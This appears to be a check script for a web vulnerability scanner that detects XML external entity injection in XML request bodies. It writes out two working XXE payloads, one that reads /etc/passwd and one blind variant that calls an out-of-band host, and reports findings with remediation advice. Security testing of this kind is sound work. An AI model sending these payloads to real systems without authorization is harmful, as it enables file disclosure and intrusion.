// XML external entities (CWE-611) on XML request bodies: a local file and an OAST URL.

fn check(ex) {
    let found = [];
    let req = history.request(ex.id);
    let ct = "";
    for h in req.headers {
        if h[0].to_lower() == "content-type" {
            ct = h[1].to_lower();
        }
    }
    let body = req.body;
    let trimmed = body;
    trimmed.trim();
    if !(ct.contains("xml") || trimmed.starts_with("<")) {
        return found;
    }
    // Keep the document's root element name.
    let doc = body;
    doc.replace("<?", "<!");
    let root = regex_find("<[A-Za-z_][A-Za-z0-9_.:-]*", doc);
    let name = if root == () { "r" } else { root.sub_string(1) };
    if name.starts_with("!") || name == "" { name = "r"; }
    let file = "<?xml version=\"1.0\"?><!DOCTYPE " + name + " [<!ENTITY kgx SYSTEM \"file:///etc/passwd\">]><" + name + ">&kgx;</" + name + ">";
    let r = scan.probe(ex.id, "", "", #{body: file, content_type: if ct == "" { "application/xml" } else { ct }});
    let m = regex_find("root:[^:\\n]*:0:0:", r.body);
    let p = #{id: "body", kind: "body", name: "xml"};
    if m != () {
        found.push(kg_issue("xxe", "XML external entity injection", "high", "certain", p, r,
            kg_around(r.body, m),
            "An external entity in the XML body was resolved and its content returned.",
            "611", "Disable DTDs and external entity resolution in the XML parser."));
    }
    let blind = "<?xml version=\"1.0\"?><!DOCTYPE " + name + " [<!ENTITY % kgo SYSTEM \"http://{{oast}}/x\"> %kgo;]><" + name + "/>";
    scan.probe(ex.id, "", "", #{body: blind, content_type: if ct == "" { "application/xml" } else { ct }});
    found
}
